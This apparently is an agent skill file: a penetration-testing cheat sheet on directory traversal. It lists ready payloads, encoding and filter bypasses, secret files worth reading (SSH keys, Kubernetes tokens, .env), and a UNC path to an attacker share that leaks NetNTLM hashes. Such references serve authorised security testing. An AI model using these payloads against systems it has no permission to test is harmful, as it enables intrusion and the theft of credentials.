---
name: directory-traversal
description: "Path/directory traversal testing. Use when a param names a file/path (download, template, lang, image) and you want to read files outside the intended dir."
metadata:
  user-invocable: "true"
---

# Directory Traversal

## Shortcut
On any file-referencing param, try `../../../../etc/passwd` (Linux) / `..\..\..\windows\win.ini` (Windows). If `../` is stripped, escalate encodings: `%2e%2e%2f`, double-encode `%252e%252e%252f`, overlong UTF-8 `%c0%ae`, mangled `....//`, null byte `%00`, or `..;/` (Nginx/Tomcat). Confirm with a known file's contents.

## Detection
- `/etc/passwd` returns `root:x:0:0:` / `win.ini` returns `[fonts]` = traversal confirmed.
- Use `/etc/hostname` or `C:\windows\win.ini` as low-sensitivity proof files.
- False positives: a 200 returning the app's default page or an error isn't a read. Match actual file content.

## Payloads
Core + encodings:
```
../../../../etc/passwd                    ..\..\..\windows\win.ini
%2e%2e%2f%2e%2e%2fetc%2fpasswd            # url-encoded
%252e%252e%252fetc%252fpasswd             # double (Spring CVE-2018-1271)
%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd      # overlong UTF-8
..%u2215..%u2215etc%u2215passwd           # unicode (Openfire CVE-2023-32315)
```
Filter bypass:
```
....//....//etc/passwd        # strip-once
..%00/..%00/etc/passwd        # null byte
/..;/..;/..;/                 # Nginx dir vs Tomcat /../
../../../etc/passwd%00.png     # extension-append bypass
```

## Bypasses
- Absolute-path accepted: just `/etc/passwd`. Base prefix required: `/var/www/images/../../../etc/passwd`.
- "Must start with allowed dir": `images/../../../../etc/passwd`. Extension forced: null byte or `%00`, or a path that keeps the required suffix.
- WAF strips sequences recursively -> `....//`; once-only -> nested `..././`.

## Escalation & Impact
- Read secrets: source, `.env`, DB configs, `/home/*/.ssh/id_rsa`, cloud/K8s tokens (`/run/secrets/kubernetes.io/serviceaccount/token`), `/proc/self/environ`.
- Windows UNC (`\\attacker\share\x`) can leak NetNTLM for cracking/relay. If the param feeds `include()`, this becomes LFI->RCE (see file-inclusion).

## Tools
- [dotdotpwn](https://github.com/wireghoul/dotdotpwn), ffuf with a traversal wordlist, Burp Intruder; [windowsblindread](https://github.com/soffensive/windowsblindread) file list.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal
- https://portswigger.net/web-security/file-path-traversal
